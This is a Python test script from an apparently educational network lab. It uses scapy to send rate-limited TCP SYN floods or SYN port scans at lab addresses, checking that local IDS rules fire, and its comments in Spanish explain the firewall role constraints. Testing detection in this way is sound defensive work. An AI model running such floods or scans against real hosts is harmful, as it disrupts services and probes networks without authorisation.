#!/usr/bin/env python3
"""SYN Flood / escaneo SYN (R5 perimetral y R4 intranet): dos reglas de local.rules, segun el puerto:

  --modo flood  (puerto DE SERVICIO: 80, 8001-8003, 8101-8105) -> "LOCAL SYN flood" (sid 9000003, 200 en 2s)
  --modo scan   (cualquier OTRO puerto)                        -> "LOCAL Port scan SYN" (sid 9000002, 80 en 5s)

Desde vm-atacante (externo), ambos modos sirven igual con cualquier destino del laboratorio.
Desde h1/h2 (rol Alumno, dentro de la intranet), R2 solo deja pasar TCP a 10.0.0.40:8001-8003: ahi SOLO
funciona --modo flood contra ese destino y esos puertos; --modo scan no llega ni a salir del switch de acceso
(se descarta en la tabla de rol, antes de que el espejo lo copie al IDS). Ver el resto de este README en
pruebas_attacks/README.md, sección "Qué no funciona por R1/R2".

    sudo python3 syn_flood.py --destino 10.0.0.40 --puerto 8001 --modo flood        # vale desde vm-atacante O h1/h2
    sudo python3 syn_flood.py --destino 10.0.0.10 --puerto 2222 --modo scan         # solo vale desde vm-atacante
"""
import argparse
import random

from _comun import limitar, requiere_scapy, validar_lab

PUERTOS_DE_SERVICIO = [80, 8001, 8002, 8003, 8101, 8102, 8103, 8104, 8105]


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--destino", default="10.0.0.40")
    ap.add_argument("--puerto", type=int, default=8001)
    ap.add_argument("--modo", choices=["flood", "scan"], default="flood")
    ap.add_argument("--count", type=int, default=None, help="por defecto: 250 (flood, umbral 200/2s) o 100 (scan, umbral 80/5s)")
    ap.add_argument("--pps", type=int, default=100)
    ap.add_argument("--dry-run", action="store_true")
    a = ap.parse_args()

    es_puerto_de_servicio = a.puerto in PUERTOS_DE_SERVICIO
    if a.modo == "flood" and not es_puerto_de_servicio:
        ap.error("--modo flood necesita un --puerto de servicio (80, 8001-8003, 8101-8105); para otro puerto usa --modo scan")
    if a.modo == "scan" and es_puerto_de_servicio:
        ap.error("--modo scan necesita un puerto que NO sea de servicio (si no, dispara sid 9000003, no 9000002)")

    count = a.count or (250 if a.modo == "flood" else 100)
    validar_lab(a.destino)
    limitar(count, a.pps)

    sid = 9000003 if a.modo == "flood" else 9000002
    print(f"SYN {a.modo} -> {a.destino}:{a.puerto}: {count} paquetes a {a.pps} pps. Regla esperada: sid {sid}.")
    if a.dry_run:
        return

    scapy = requiere_scapy()
    scapy.conf.verb = 0
    paquetes = [scapy.IP(dst=a.destino) / scapy.TCP(sport=random.randint(20000, 60000), dport=a.puerto,
                flags="S", seq=random.randint(0, 2**32 - 1)) for _ in range(count)]
    scapy.send(paquetes, inter=1.0 / a.pps)
    print("listo.")


if __name__ == "__main__":
    main()
